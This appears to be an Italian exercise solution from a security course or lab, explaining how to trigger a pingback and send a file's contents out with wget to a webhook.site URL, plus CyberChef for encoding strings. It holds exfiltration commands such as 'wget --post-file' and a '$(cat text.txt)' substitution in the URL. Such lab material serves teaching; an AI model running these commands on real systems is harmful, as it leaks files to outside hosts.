# Soluzione

Per effettuare un pingback, si utilizza una chiamata a wget o cURL, utilizzando un URL proprio. Il metodo proposto a lezione è [webhook.site]():
```
wget <your-webhook.site-URL>
```

Per allegare dei file si può allegare un file alla chiamata come dati POST, oppure si aggiunge all'URL:
```
wget --post-file text.txt <your-webhook.site-URL>
wget <your-webhook.site-URL>/$(cat text.txt)
```
Utilizzando il secondo metodo, il contenuto del file potrebbe essere necessario modificare il file utilizzando escape code HTML. 

[Cyberchef](https://gchq.github.io/CyberChef/) permette di alterare e modificare in qualche modo delle stringhe. 
Utilizzando questo strumento si possono testare per decodificare e codificare stringhe restituite in formati molto diversi. 
